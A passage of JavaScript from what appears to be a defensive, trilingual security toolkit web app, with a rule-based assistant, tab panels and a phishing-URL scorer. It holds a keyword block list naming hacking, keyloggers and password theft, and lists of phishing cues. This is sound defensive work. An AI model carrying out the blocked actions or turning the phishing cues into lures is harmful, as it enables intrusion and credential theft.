 en:["How do I secure my Wi-Fi & router?","MFA and passwords","Phishing triage","What if my account is hacked?","3-2-1 backups","Secure coding & OWASP","Linux hardening","HTTP security headers"],
 nl:["Hoe beveilig ik wifi & router?","MFA en wachtwoorden","Phishing-triage","Wat als mijn account is gehackt?","3-2-1 back-ups","Veilig programmeren & OWASP","Linux-hardening","HTTP-security-headers"]};
var OFFENSIVE = ["exploit","malware","ransomware code","keylogger","brute force tool","crack password","hack into","اخترق موقع","اختراق موقع","صنع فيروس","برمجية خبيثة","سرقة كلمة","تهكير","hacken van","malware maken","wachtwoord kraken"];
function normalize(s){ return String(s||"").toLowerCase().replace(/[ً-ٰٟ]/g,"").replace(/إ|أ|آ/g,"ا").replace(/ة/g,"ه").replace(/ى/g,"ي"); }
function assistantReply(q){
  var nq = normalize(q);
  for(var i=0;i<OFFENSIVE.length;i++){ if(nq.indexOf(normalize(OFFENSIVE[i]))>-1){
    return {title:null, body:{ar:"أقدّم إرشادات دفاعية فقط، لذا لا أستطيع المساعدة في الاختراق أو البرمجيات الخبيثة أو سرقة البيانات. لكن يسعدني مساعدتك في الحماية منها: تحصين الحسابات، فرز التصيّد، النسخ الاحتياطي، أو الاستجابة للحوادث.",en:"I provide defensive guidance only, so I cannot help with hacking, malware, or stealing data. I am glad to help you defend against them instead: account hardening, phishing triage, backups, or incident response.",nl:"Ik geef alleen defensief advies, dus ik kan niet helpen met hacken, malware of datadiefstal. Ik help je graag om je ertegen te verdedigen: account-hardening, phishing-triage, back-ups of incidentrespons."}[LANG]};
  }}
  var best=null, bestScore=0;
  KB.forEach(function(topic){
    var score=0;
    topic.kw.forEach(function(k){ if(nq.indexOf(normalize(k))>-1) score += k.length>4?2:1; });
    if(score>bestScore){ bestScore=score; best=topic; }
  });
  if(best && bestScore>0){
    var loc = best[LANG] || best.en;
    return {title:loc.t, bullets:loc.b};
  }
  var topics = KB.map(function(t){ return (t[LANG]||t.en).t; }).join(" · ");
  return {title:null, body:{ar:"بصراحة: أنا مساعد محلي قائم على قواعد ومعرفة مدمجة، ولم أجد موضوعاً مطابقاً لسؤالك في قاعدتي. المواضيع التي أعرفها:",en:"Honestly: I am a local rule-based assistant with a built-in knowledge base, and I found no matching topic for your question. Topics I know:",nl:"Eerlijk gezegd: ik ben een lokale, regelgebaseerde assistent met ingebouwde kennis en ik vond geen passend onderwerp voor je vraag. Onderwerpen die ik ken:"}[LANG], bullets:[topics]};
}

/* ================= App shell: tabs & panels ================= */
var ICONS = {
 assistant:'<path d="M4 5h16v11H9l-5 4z"/>', phishing:'<circle cx="11" cy="11" r="7"/><path d="M21 21l-4.3-4.3"/>',
 headers:'<path d="M4 6h16M4 12h16M4 18h10"/>', email:'<rect x="3" y="5" width="18" height="14" rx="2"/><path d="M3 7l9 6 9-6"/>',
 logs:'<rect x="4" y="3" width="16" height="18" rx="2"/><path d="M8 8h8M8 12h8M8 16h5"/>',
 secrets:'<rect x="5" y="11" width="14" height="9" rx="2"/><path d="M8 11V8a4 4 0 018 0v3"/>',
 sectxt:'<path d="M6 2h9l5 5v15H6z"/><path d="M14 2v6h6"/>',
 toolkit:'<path d="M14.7 6.3a4 4 0 105.4 5.4L14 17.8a2.1 2.1 0 01-3-3l6.1-6.1a4 4 0 01-2.4-2.4z"/>',
 checklist:'<path d="M4 6l2 2 4-4M4 14l2 2 4-4M13 6h7M13 14h7M13 20h7M4 20l2 2 4-4" transform="translate(0,-2)"/>',
 playbook:'<path d="M12 3l9 16H3z"/><path d="M12 10v4M12 17.5v.5"/>',
 guides:'<path d="M4 19V5a2 2 0 012-2h13v16H6a2 2 0 00-2 2zm0 0a2 2 0 002 2h13"/>',
 about:'<circle cx="12" cy="12" r="9"/><path d="M12 11v5M12 8v.5"/>'
};
function icon(name){ return '<svg width="19" height="19" viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="1.8" stroke-linecap="round" stroke-linejoin="round" aria-hidden="true">'+ICONS[name]+'</svg>'; }
var TABS = [
 {id:"assistant",group:"core"},{id:"phishing",group:"core"},{id:"headers",group:"core"},{id:"email",group:"core"},
 {id:"logs",group:"core"},{id:"secrets",group:"core"},{id:"sectxt",group:"core"},
 {id:"toolkit",group:"extra"},{id:"checklist",group:"extra"},{id:"playbook",group:"extra"},{id:"guides",group:"extra"},{id:"about",group:"extra"}
];
function howBox(key){ return '<details class="how"><summary data-i18n="howScore"></summary><p data-i18n="'+key+'"></p></details>'; }
function resultBox(id){ return '<div class="result" id="'+id+'" hidden></div>'; }
function emptyBox(id){ return '<div class="empty-msg" id="'+id+'" hidden data-i18n="emptyInput"></div>'; }

function panelsHTML(){
 return ''
 /* ---- Assistant ---- */
 +'<section class="panel" role="tabpanel" id="panel-assistant" aria-labelledby="tab-assistant">'
 +'<h3 data-i18n="asTitle"></h3><p class="sub" data-i18n="asSub"></p>'
 +'<p class="notice"><span data-i18n="asNotice"></span><br><span data-i18n="asHonest"></span><br><span data-i18n="offlineNote"></span></p>'
 +'<p class="field-label" style="margin-top:0" data-i18n="asTopics"></p><div class="chips" id="asChips"></div>'
 +'<div class="chat-log" id="chatLog" aria-live="polite"></div>'
 +'<label class="field-label" for="asInput" data-i18n="asLabel"></label>'
 +'<textarea id="asInput" rows="3" data-i18n-ph="asPh"></textarea>'
 +'<div class="row"><button type="button" class="btn" id="asClear" data-i18n="asClear"></button><span class="spacer"></span>'
 +'<button type="button" class="btn primary" id="asSend" data-i18n="asSend"></button></div></section>'
 /* ---- Phishing ---- */
 +'<section class="panel" role="tabpanel" id="panel-phishing" aria-labelledby="tab-phishing" hidden>'
 +'<h3 data-i18n="phTitle"></h3><p class="sub" data-i18n="phSub"></p>'
 +'<label class="field-label" for="phInput" data-i18n="phLabel"></label>'
 +'<textarea id="phInput" class="mono" data-i18n-ph="phPh"></textarea>'
 +'<div class="row"><button type="button" class="btn small" id="phSampleBad" data-i18n="sampleBad"></button>'
 +'<button type="button" class="btn small" id="phSampleGood" data-i18n="sampleGood"></button>'
 +'<button type="button" class="btn small ghost" id="phClear" data-i18n="clear"></button><span class="spacer"></span>'
 +'<button type="button" class="btn primary" id="phAnalyze" data-i18n="analyze"></button></div>'
 +emptyBox("phEmpty")+resultBox("phResult")+howBox("phHow")+'</section>'
 /* ---- Headers ---- */
 +'<section class="panel" role="tabpanel" id="panel-headers" aria-labelledby="tab-headers" hidden>'
 +'<h3 data-i18n="hdTitle"></h3><p class="sub" data-i18n="hdSub"></p>'
 +'<label class="field-label" for="hdInput" data-i18n="hdLabel"></label>'
 +'<textarea id="hdInput" class="mono" data-i18n-ph="hdPh"></textarea>'
 +'<div class="row"><button type="button" class="btn small" id="hdSample" data-i18n="sample"></button>'
 +'<button type="button" class="btn small ghost" id="hdClear" data-i18n="clear"></button><span class="spacer"></span>'
 +'<button type="button" class="btn primary" id="hdAnalyze" data-i18n="analyze"></button></div>'
 +emptyBox("hdEmpty")+resultBox("hdResult")+howBox("hdHow")+'</section>'
 /* ---- Email ---- */
 +'<section class="panel" role="tabpanel" id="panel-email" aria-labelledby="tab-email" hidden>'
 +'<h3 data-i18n="emTitle"></h3><p class="sub" data-i18n="emSub"></p>'
 +'<label class="field-label" for="emInput" data-i18n="emLabel"></label>'
 +'<textarea id="emInput" class="mono" data-i18n-ph="emPh"></textarea>'
 +'<div class="row"><button type="button" class="btn small" id="emSampleBad" data-i18n="sampleBad"></button>'
 +'<button type="button" class="btn small" id="emSampleGood" data-i18n="sampleGood"></button>'
 +'<button type="button" class="btn small ghost" id="emClear" data-i18n="clear"></button><span class="spacer"></span>'
 +'<button type="button" class="btn primary" id="emAnalyze" data-i18n="analyze"></button></div>'
 +emptyBox("emEmpty")+resultBox("emResult")+howBox("emHow")+'</section>'
 /* ---- Logs ---- */
 +'<section class="panel" role="tabpanel" id="panel-logs" aria-labelledby="tab-logs" hidden>'
 +'<h3 data-i18n="lgTitle"></h3><p class="sub" data-i18n="lgSub"></p>'
 +'<label class="field-label" for="lgInput" data-i18n="lgLabel"></label>'
 +'<textarea id="lgInput" class="mono" data-i18n-ph="lgPh"></textarea>'
 +'<div class="row"><button type="button" class="btn small" id="lgSample" data-i18n="sample"></button>'
 +'<button type="button" class="btn small ghost" id="lgClear" data-i18n="clear"></button><span class="spacer"></span>'
 +'<button type="button" class="btn primary" id="lgAnalyze" data-i18n="analyze"></button></div>'
 +emptyBox("lgEmpty")+resultBox("lgResult")+howBox("lgHow")+'</section>'
 /* ---- Secrets ---- */
 +'<section class="panel" role="tabpanel" id="panel-secrets" aria-labelledby="tab-secrets" hidden>'
 +'<h3 data-i18n="scTitle"></h3><p class="sub" data-i18n="scSub"></p>'
 +'<label class="field-label" for="scInput" data-i18n="scLabel"></label>'
 +'<textarea id="scInput" class="mono" data-i18n-ph="scPh"></textarea>'
 +'<div class="row"><button type="button" class="btn small" id="scSample" data-i18n="sample"></button>'
 +'<button type="button" class="btn small ghost" id="scClear" data-i18n="clear"></button><span class="spacer"></span>'
 +'<button type="button" class="btn primary" id="scAnalyze" data-i18n="analyze"></button></div>'
 +emptyBox("scEmpty")+resultBox("scResult")+howBox("scHow")
 +'<div class="result"><h4 style="margin:0" data-i18n="pwTitle"></h4>'
 +'<label class="field-label" for="pwInput" data-i18n="pwLabel"></label>'
 +'<div class="pw-wrap"><input type="password" id="pwInput" autocomplete="off" data-i18n-ph="pwPh">'
 +'<button type="button" class="btn small toggle-pw" id="pwToggle" aria-pressed="false" data-i18n="show"></button></div>'
 +'<div id="pwResult"></div>'+howBox("pwHow")+'</div></section>'
 /* ---- security.txt ---- */
 +'<section class="panel" role="tabpanel" id="panel-sectxt" aria-labelledby="tab-sectxt" hidden>'
 +'<h3 data-i18n="stTitle"></h3><p class="sub" data-i18n="stSub"></p>'
 +'<div class="seg" role="group" aria-label="security.txt mode">'
 +'<button type="button" id="stModeVal" aria-pressed="true" data-i18n="stValidate"></button>'
 +'<button type="button" id="stModeGen" aria-pressed="false" data-i18n="stGenerate"></button></div>'
 +'<div id="stValPane"><label class="field-label" for="stInput" data-i18n="stValLabel"></label>'
 +'<textarea id="stInput" class="mono" data-i18n-ph="stValPh"></textarea>'
 +'<div class="row"><button type="button" class="btn small" id="stSample" data-i18n="sample"></button>'
 +'<button type="button" class="btn small ghost" id="stClear" data-i18n="clear"></button><span class="spacer"></span>'
 +'<button type="button" class="btn primary" id="stAnalyze" data-i18n="analyze"></button></div>'
 +emptyBox("stEmpty")+resultBox("stResult")+'</div>'
 +'<div id="stGenPane" hidden><div class="grid2">'
 +'<div><label class="field-label" for="stContact" data-i18n="stContact"></label><input type="text" id="stContact" class="mono" placeholder="mailto:security@example.com"></div>'
 +'<div><label class="field-label" for="stExpires" data-i18n="stExpires"></label><input type="date" id="stExpires"></div>'
 +'<div><label class="field-label" for="stEncryption" data-i18n="stEncryption"></label><input type="text" id="stEncryption" class="mono" placeholder="https://example.com/pgp-key.txt"></div>'
 +'<div><label class="field-label" for="stLangs" data-i18n="stLangs"></label><input type="text" id="stLangs" class="mono" placeholder="ar, en, nl"></div>'
 +'<div><label class="field-label" for="stCanonical" data-i18n="stCanonical"></label><input type="text" id="stCanonical" class="mono" placeholder="https://example.com/.well-known/security.txt"></div>'
 +'<div><label class="field-label" for="stPolicy" data-i18n="stPolicy"></label><input type="text" id="stPolicy" class="mono" placeholder="https://example.com/security-policy"></div>'
 +'<div><label class="field-label" for="stAck" data-i18n="stAck"></label><input type="text" id="stAck" class="mono" placeholder="https://example.com/hall-of-fame"></div>'
 +'</div><label class="field-label" data-i18n="stPreview"></label><pre class="code" id="stPreview"></pre>'
 +'<div class="row"><button type="button" class="btn" id="stCopy" data-i18n="stCopyFile"></button>'
 +'<button type="button" class="btn primary" id="stDownload" data-i18n="stDownload"></button></div></div>'
 +howBox("stHow")+'</section>'
 /* ---- Toolkit ---- */
 +'<section class="panel" role="tabpanel" id="panel-toolkit" aria-labelledby="tab-toolkit" hidden>'
 +'<h3 data-i18n="tkTitle"></h3><p class="sub" data-i18n="tkSub"></p>'
 +'<div class="card"><h4 data-i18n="genTitle"></h4>'
 +'<label class="field-label" for="genLen"><span data-i18n="genLen"></span>: <span id="genLenVal">20</span></label>'
 +'<input type="range" id="genLen" min="8" max="64" value="20">'
 +'<div class="opt-row">'
 +'<label><input type="checkbox" id="genLower" checked><span data-i18n="genLower"></span></label>'
 +'<label><input type="checkbox" id="genUpper" checked><span data-i18n="genUpper"></span></label>'
 +'<label><input type="checkbox" id="genDigits" checked><span data-i18n="genDigits"></span></label>'
 +'<label><input type="checkbox" id="genSymbols" checked><span data-i18n="genSymbols"></span></label></div>'
 +'<div class="gen-out"><input type="text" id="genOut" readonly aria-label="Generated password">'
 +'<button type="button" class="btn" id="genCopy" data-i18n="copy"></button></div>'
 +'<div class="row"><button type="button" class="btn primary" id="genBtn" data-i18n="genBtn"></button>'
 +'<span id="genEntropy" style="color:var(--muted)"></span></div></div>'
 +'<div class="card" style="margin-top:16px"><h4 data-i18n="hashTitle"></h4>'
 +'<label class="field-label" for="hashInput" data-i18n="hashLabel"></label>'
 +'<textarea id="hashInput" data-i18n-ph="hashPh" style="min-height:76px"></textarea>'
 +'<div class="row"><button type="button" class="btn primary" id="hashBtn" data-i18n="hashBtn"></button></div>'
 +emptyBox("hashEmpty")+'<div id="hashResult"></div>'
 +'<p style="color:var(--muted);font-size:.93rem" data-i18n="hashNote"></p></div></section>'
 /* ---- Checklist ---- */
 +'<section class="panel" role="tabpanel" id="panel-checklist" aria-labelledby="tab-checklist" hidden>'
 +'<h3 data-i18n="clTitle"></h3><p class="sub" data-i18n="clSub"></p>'
 +'<div class="score-head"><div class="ring" id="clRing"></div>'
 +'<div><span class="sev info" id="clCount"></span><p class="verdict" id="clMsg"></p></div></div>'
 +'<div id="clBody"></div>'
 +'<div class="row"><button type="button" class="btn" id="clReset" data-i18n="clReset"></button></div></section>'
 /* ---- Playbook ---- */
 +'<section class="panel" role="tabpanel" id="panel-playbook" aria-labelledby="tab-playbook" hidden>'
 +'<h3 data-i18n="pbTitle"></h3><p class="sub" data-i18n="pbSub"></p>'
 +'<div class="seg" id="pbSeg" role="group" aria-label="Scenario"></div>'
 +'<div class="meter" aria-hidden="true"><i id="pbMeter"></i></div>'
 +'<div class="progress-line"><span id="pbCount"></span><span id="pbPct"></span></div>'
 +'<div class="check-list" id="pbSteps"></div>'
 +'<div class="row"><button type="button" class="btn" id="pbReset" data-i18n="pbReset"></button></div></section>'
 /* ---- Guides ---- */
 +'<section class="panel" role="tabpanel" id="panel-guides" aria-labelledby="tab-guides" hidden>'
 +'<h3 data-i18n="gdTitle"></h3><p class="sub" data-i18n="gdSub"></p>'
 +'<div class="guides-grid" id="gdBody"></div></section>'
 /* ---- About ---- */
 +'<section class="panel" role="tabpanel" id="panel-about" aria-labelledby="tab-about" hidden>'
 +'<h3 data-i18n="abTitle"></h3><p class="sub" data-i18n="abSub"></p>'
 +'<div class="grid2">'
 +'<div class="card"><h4 data-i18n="abPrivacyT"></h4><p data-i18n="abPrivacy"></p></div>'
 +'<div class="card"><h4 data-i18n="abStdT"></h4><p data-i18n="abStd"></p>'
 +'<div class="std-list"><span>OWASP</span><span>MITRE ATT&amp;CK</span><span>NIST CSF 2.0</span><span>CIS Controls v8</span><span>RFC 9116</span><span>GDPR/AVG</span></div></div>'
 +'<div class="card"><h4 data-i18n="abAccT"></h4><p data-i18n="abAcc"></p></div>'
 +'<div class="card"><h4 data-i18n="abLicT"></h4><p data-i18n="abLic"></p></div>'
 +'</div></section>';
}
function buildShell(){
  var nav = document.getElementById("tablist");
  var html = '<p class="nav-label" data-i18n="navCore"></p>';
  TABS.forEach(function(t,i){
    if(t.group==="extra" && TABS[i-1].group==="core") html += '<p class="nav-label" data-i18n="navExtra"></p>';
    html += '<button type="button" role="tab" id="tab-'+t.id+'" aria-controls="panel-'+t.id+'" aria-selected="'+(i===0?"true":"false")+'" data-tab="'+t.id+'">'+icon(t.id)+'<span data-i18n="tab_'+t.id+'"></span></button>';
  });
  nav.innerHTML = html;
  document.getElementById("panels").innerHTML = panelsHTML();
  nav.addEventListener("click",function(e){
    var b = e.target.closest("[data-tab]"); if(b) selectTab(b.getAttribute("data-tab"));
  });
  nav.addEventListener("keydown",function(e){
    if(e.key!=="ArrowDown"&&e.key!=="ArrowUp"&&e.key!=="ArrowRight"&&e.key!=="ArrowLeft") return;
    var cur = document.activeElement.closest("[data-tab]"); if(!cur) return;
    var idx = TABS.findIndex(function(t){return t.id===cur.getAttribute("data-tab");});
    var dir = (e.key==="ArrowDown"||e.key==="ArrowRight")?1:-1;
    if(document.dir==="rtl" && (e.key==="ArrowRight"||e.key==="ArrowLeft")) dir = -dir;
    var next = TABS[(idx+dir+TABS.length)%TABS.length];
    selectTab(next.id); document.getElementById("tab-"+next.id).focus(); e.preventDefault();
  });
  document.querySelectorAll("[data-goto]").forEach(function(b){
    b.addEventListener("click",function(){ selectTab(b.getAttribute("data-goto")); document.getElementById("main").scrollIntoView({behavior:"smooth",block:"start"}); });
  });
}
function selectTab(id){
  TABS.forEach(function(t){
    document.getElementById("tab-"+t.id).setAttribute("aria-selected", t.id===id?"true":"false");
    document.getElementById("panel-"+t.id).hidden = t.id!==id;
  });
}
function applyI18n(){
  document.documentElement.lang = LANG;
  document.documentElement.dir = LANG==="ar" ? "rtl" : "ltr";
  document.querySelectorAll("[data-i18n]").forEach(function(el){ el.textContent = T(el.getAttribute("data-i18n")); });
  document.querySelectorAll("[data-i18n-html]").forEach(function(el){ el.innerHTML = T(el.getAttribute("data-i18n-html")); });
  document.querySelectorAll("[data-i18n-ph]").forEach(function(el){ el.placeholder = T(el.getAttribute("data-i18n-ph")); });
  document.querySelectorAll(".lang-switch button").forEach(function(b){ b.setAttribute("aria-pressed", b.getAttribute("data-lang")===LANG?"true":"false"); });
  var gl=document.getElementById("genLen"); if(gl) gl.setAttribute("aria-label",T("genLen"));
  document.querySelectorAll(".opt-row label").forEach(function(l){ var inp=l.querySelector("input"), sp=l.querySelector("span"); if(inp&&sp) inp.setAttribute("aria-label",sp.textContent); });
  var pw = document.getElementById("pwToggle");
  if(pw) pw.textContent = document.getElementById("pwInput").type==="password" ? T("show") : T("hide");
}
var toastTimer=null;
function toast(msg){
  var el=document.getElementById("toast"); el.textContent=msg; el.classList.add("show");
  clearTimeout(toastTimer); toastTimer=setTimeout(function(){el.classList.remove("show");},2600);
}
function copyText(text){
  function fallback(){
    var ta=document.createElement("textarea"); ta.value=text; ta.style.position="fixed"; ta.style.opacity="0";
    document.body.appendChild(ta); ta.select();
    try{ document.execCommand("copy"); toast(T("copied")); }catch(e){ toast(T("copyFail")); }
    document.body.removeChild(ta);
  }
  if(navigator.clipboard && navigator.clipboard.writeText){
    navigator.clipboard.writeText(text).then(function(){toast(T("copied"));},fallback);
  } else fallback();
}
function ringHTML(score,color){
  var r=44, c=2*Math.PI*r, off=c*(1-Math.max(0,Math.min(100,score))/100);
  var aria=L3("المؤشر "+Math.round(score)+" من 100","Score "+Math.round(score)+" of 100","Score "+Math.round(score)+" van 100");
  return '<div class="ring" role="img" aria-label="'+esc(aria)+'"><svg width="104" height="104" viewBox="0 0 104 104" aria-hidden="true">'
   +'<circle class="ring-bg" cx="52" cy="52" r="'+r+'" fill="none" stroke-width="9"/>'
   +'<circle class="ring-fg" cx="52" cy="52" r="'+r+'" fill="none" stroke="'+color+'" stroke-width="9" stroke-linecap="round" stroke-dasharray="'+c.toFixed(1)+'" stroke-dashoffset="'+off.toFixed(1)+'"/></svg>'
   +'<div class="ring-num"><div>'+Math.round(score)+'<small>'+esc(T("scoreOf"))+'</small></div></div></div>';
}
function sevOf(score){ return score>=75?"CRITICAL":score>=50?"HIGH":score>=25?"MEDIUM":score>=10?"LOW":"MINIMAL"; }
function sevColor(sev){ return {CRITICAL:"#f87171",HIGH:"#fb923c",MEDIUM:"#fbbf24",LOW:"#34d399",MINIMAL:"#34d399",INFO:"#60a5fa"}[sev]; }
function findingsHTML(findings){
  if(!findings.length) return "";
  return '<ul class="findings">'+findings.map(function(f){
    return '<li><span class="dot '+f.level+'"></span><div><b>'+esc(f.title)+(f.mitre?' <span class="mitre">'+esc(f.mitre)+'</span>':"")+'</b>'+(f.desc?'<span>'+esc(f.desc)+'</span>':"")+'</div></li>';
  }).join("")+'</ul>';
}
function nextStepsHTML(steps){
  if(!steps || !steps.length) return "";
  return '<div class="next-steps"><h4>'+esc(T("nextSteps"))+'</h4><ol>'+steps.map(function(s){return '<li>'+esc(s)+'</li>';}).join("")+'</ol></div>';
}
function L3(ar,en,nl){ return LANG==="ar"?ar:(LANG==="nl"?nl:en); }

/* ================= Assistant UI ================= */
var chatStarted=false;
function renderChips(){
  document.getElementById("asChips").innerHTML = CHIPS[LANG].map(function(c){
    return '<button type="button" class="chip">'+esc(c)+'</button>';
  }).join("");
  document.querySelectorAll("#asChips .chip").forEach(function(b){
    b.addEventListener("click",function(){ askAssistant(b.textContent); });
  });
}
function addMsg(who,html){
  var log=document.getElementById("chatLog");
  var div=document.createElement("div"); div.className="msg "+who;
  div.innerHTML='<div class="who">'+esc(who==="user"?T("asYou"):T("asBot"))+'</div>'+html;
  log.appendChild(div); log.scrollTop=log.scrollHeight; return div;
}
var chatHasUserMsg=false;
function welcomeMsg(){ addMsg("bot","<p>"+esc(T("asWelcome"))+"</p>"); }
function askAssistant(q){
  q=String(q||"").trim(); if(!q) return;
  chatHasUserMsg=true;
  addMsg("user","<p>"+esc(q)+"</p>");
  document.getElementById("asInput").value="";
  var typing=addMsg("bot",'<span class="typing" aria-label="…"><i></i><i></i><i></i></span>');
  setTimeout(function(){
    var r=assistantReply(q), html="";
    if(r.title) html+="<p><b>"+esc(r.title)+"</b></p>";
    if(r.body) html+="<p>"+esc(r.body)+"</p>";
    if(r.bullets) html+="<ul>"+r.bullets.map(function(b){return "<li>"+esc(b)+"</li>";}).join("")+"</ul>";
    typing.innerHTML='<div class="who">'+esc(T("asBot"))+'</div>'+html;
    var log=document.getElementById("chatLog"); log.scrollTop=log.scrollHeight;
  },550);
}
function initAssistant(){
  renderChips(); welcomeMsg(); chatStarted=true;
  document.getElementById("asSend").addEventListener("click",function(){ askAssistant(document.getElementById("asInput").value); });
  document.getElementById("asInput").addEventListener("keydown",function(e){
    if(e.key==="Enter" && !e.shiftKey){ e.preventDefault(); askAssistant(this.value); }
  });
  document.getElementById("asClear").addEventListener("click",function(){
    document.getElementById("chatLog").innerHTML=""; chatHasUserMsg=false; welcomeMsg();
  });
}

/* ================= Phishing (deterministic, language-independent scoring) ================= */
/* PARITY-BEGIN: phishing — weights/conditions mirror lib/phishing.js exactly (v1.0.4).
   test/parity.test.js extracts this block and asserts UI score === CLI score. */
var URGENCY = ["urgent","immediately","act now","verify your account","account suspended","account will be closed","unusual activity","confirm your identity","password expires","limited time","final notice","click here","update your payment","security alert","locked","suspended","عاجل","فوراً","فورا","تحقق من حسابك","تم تعليق حسابك","سيتم إغلاق حسابك","نشاط غير معتاد","أكد هويتك","انقر هنا","تنبيه أمني","انتهت صلاحية","dringend","onmiddellijk","verifieer uw account","account geblokkeerd","rekening geblokkeerd","ongebruikelijke activiteit","bevestig uw identiteit","klik hier","laatste waarschuwing","uw pas wordt geblokkeerd","verify now","will be closed","within 24 hours","تحقق الآن","تحقق الان","سيتم إغلاق","سيتم اغلاق","إشعار أخير","خلال 24 ساعة","verifieer nu","binnen 24 uur"];
var CRED_REQ = ["enter your password","confirm your password","login credentials","verification code","one-time code","card number","أدخل كلمة المرور","ادخل كلمة المرور","رمز التحقق","بيانات البطاقة","voer uw wachtwoord in","verificatiecode","kaartnummer"];
var BRANDS = [
 {name:"paypal",domains:["paypal.com","paypal.nl"]},{name:"microsoft",domains:["microsoft.com","live.com","outlook.com","office.com"]},
 {name:"apple",domains:["apple.com","icloud.com"]},{name:"amazon",domains:["amazon.com","amazon.nl","amazon.de"]},
 {name:"google",domains:["google.com","google.nl","gmail.com"]},{name:"netflix",domains:["netflix.com"]},
 {name:"ing",domains:["ing.nl"]},{name:"abnamro",domains:["abnamro.nl"]},{name:"rabobank",domains:["rabobank.nl"]},
 {name:"belastingdienst",domains:["belastingdienst.nl"]},{name:"digid",domains:["digid.nl"]},
 {name:"postnl",domains:["postnl.nl"]},{name:"bunq",domains:["bunq.com"]},
 {name:"facebook",domains:["facebook.com"]},{name:"instagram",domains:["instagram.com"]},{name:"whatsapp",domains:["whatsapp.com"]}
];
var BAD_TLD = ["zip","mov","xyz","top","click","link","gq","tk","ml","cf","ga","work","support","online","site","fun","icu","buzz","rest","quest"];
var CRED_WORDS = ["login","signin","sign-in","verify","secure","account","password","wallet","recover","auth","update"];
function extractUrlsUI(text){
  var matches = String(text).match(/https?:\/\/[^\s<>"')\]]+/gi) || [];
  var bare = String(text).match(/\b(?:[a-z0-9-]+\.)+(?:com|nl|net|org|io|xyz|top|click|zip|info|online|site)\b(?:\/[^\s<>"')\]]*)?/gi) || [];
  var all = matches.slice();
  bare.forEach(function(b){ if(!all.some(function(u){return u.indexOf(b)>-1;})) all.push(b); });
  return all.filter(function(u,i){ return all.indexOf(u)===i; });
}
function analyzePhishing(text){
  var findings=[], score=0;
  var lower=String(text).toLowerCase();
  var urls=extractUrlsUI(text);
  function add(points,level,ar,en,nl,descAr,descEn,descNl){
    score+=points;
    findings.push({level:level,points:points,title:L3(ar,en,nl),desc:L3(descAr||"",descEn||"",descNl||"")});
  }
  if(!urls.length) findings.push({level:"green",points:0,title:L3("لا رابط في النص — التقييم على الصياغة فقط","No URL found in the text; scoring is based on wording only.","Geen URL gevonden; score is alleen op formulering gebaseerd."),desc:""});
  urls.forEach(function(raw){
    var url=null;
    try{ url=new URL(/^https?:\/\//i.test(raw)?raw:"http://"+raw); }catch(e){}
    if(!url){ add(10,"amber","تعذّر تحليل رابط","Could not parse URL: "+raw,"Kon URL niet parsen: "+raw,"","",""); return; }
    var host=url.hostname.toLowerCase();
    var isIp=/^\d{1,3}(\.\d{1,3}){3}$/.test(host)||host.indexOf(":")>-1;
    if(isIp) add(30,"red","رابط يستخدم عنوان IP خاماً","URL uses a raw IP address ("+host+")","URL gebruikt een ruw IP-adres ("+host+")","الخدمات الشرعية تستخدم أسماء نطاقات، لا عناوين IP مباشرة.","Legitimate services use domain names, not bare IP addresses.","Legitieme diensten gebruiken domeinnamen, geen kale IP-adressen.");
    if(host.indexOf("xn--")>-1) add(25,"red","نطاق Punycode (احتمال انتحال بصري)","Punycode domain ("+host+") can imitate a trusted brand","Punycode-domein ("+host+") kan een vertrouwd merk imiteren","ترميز xn-- قد يخفي أحرفاً تشبه علامة تجارية معروفة.","xn-- encoding can hide characters that imitate a well-known brand.","xn-- codering kan tekens verbergen die een bekend merk imiteren.");
    if(raw.indexOf("@")>-1) add(20,"red","علامة @ في الرابط تخفي الوجهة الحقيقية","@ sign in URL hides the real destination","@-teken in URL verbergt de echte bestemming","المتصفح يذهب إلى ما بعد @، لا إلى الاسم الظاهر قبلها.","Browsers go to what follows the @, not the name shown before it.","Browsers gaan naar wat na de @ komt, niet de naam ervoor.");
    if(url.protocol==="http:") add(15,"orange","اتصال HTTP غير مشفّر","Unencrypted HTTP connection","Onversleutelde HTTP-verbinding","أي بيانات تُدخلها قد تُقرأ أثناء النقل.","Anything you enter could be read in transit.","Alles wat je invoert kan onderweg worden gelezen.");
    var labels=host.split(".").filter(Boolean), tld=labels[labels.length-1];
    if(!isIp && labels.length>=5) add(15,"orange","نطاقات فرعية كثيرة ("+(labels.length-2)+")","Host "+host+" has "+(labels.length-2)+" subdomains","Host "+host+" heeft "+(labels.length-2)+" subdomeinen","حيلة شائعة لجعل الرابط يبدو تابعاً لجهة موثوقة.","A common obfuscation trick.","Een veelgebruikte verhullingstruc.");
    else if(!isIp && labels.length===4) add(8,"amber","نطاقات فرعية متعددة","Host "+host+" has several subdomains","Host "+host+" heeft meerdere subdomeinen","تحقق من النطاق القابل للتسجيل بعناية.","Check the registrable domain carefully.","Controleer het registreerbare domein zorgvuldig.");
    if(BAD_TLD.indexOf(tld)>-1) add(12,"orange","امتداد نطاق عالي المخاطر (."+tld+")","Top-level domain ."+tld+" is frequently abused for phishing","Topleveldomein ."+tld+" wordt vaak misbruikt voor phishing","امتدادات رخيصة تُستخدم بكثرة في حملات التصيّد.","Cheap extensions heavily abused in phishing campaigns.","Goedkope extensies die veel worden misbruikt bij phishing.");
    if((host.match(/-/g)||[]).length>=3) add(8,"amber","شرطات كثيرة في اسم النطاق","Host "+host+" contains many hyphens","Host "+host+" bevat veel koppeltekens","نمط شائع في النطاقات المقلِّدة.","Typical of lookalike domains.","Typisch voor lookalike-domeinen.");
    if(raw.length>90) add(8,"amber","رابط طويل جداً ("+raw.length+" حرفاً)","URL is unusually long ("+raw.length+" characters)","URL is ongewoon lang ("+raw.length+" tekens)","الطول المفرط يخفي الوجهة الحقيقية غالباً.","Excessive length often hides the real destination.","Overmatige lengte verbergt vaak de echte bestemming.");
    var enc=(url.pathname.match(/%[0-9a-f]{2}/gi)||[]).length;
    if(/%[0-9a-f]{2}/i.test(url.pathname) && enc>=3) add(8,"amber","مسار رابط مرمّز بكثافة","URL path is heavily percent-encoded","URL-pad is zwaar percent-gecodeerd","الترميز قد يخفي الوجهة الحقيقية.","Encoding can hide the real target.","Codering kan het echte doel verbergen.");
    /* brand impersonation counted ONCE per URL, however many brand words match */
    for(var i=0;i<BRANDS.length;i++){
      var brand=BRANDS[i], registrable=labels.slice(-2).join("."), squashed=host.replace(/[-.]/g,"");
      if(squashed.indexOf(brand.name)>-1 && brand.domains.indexOf(registrable)===-1){
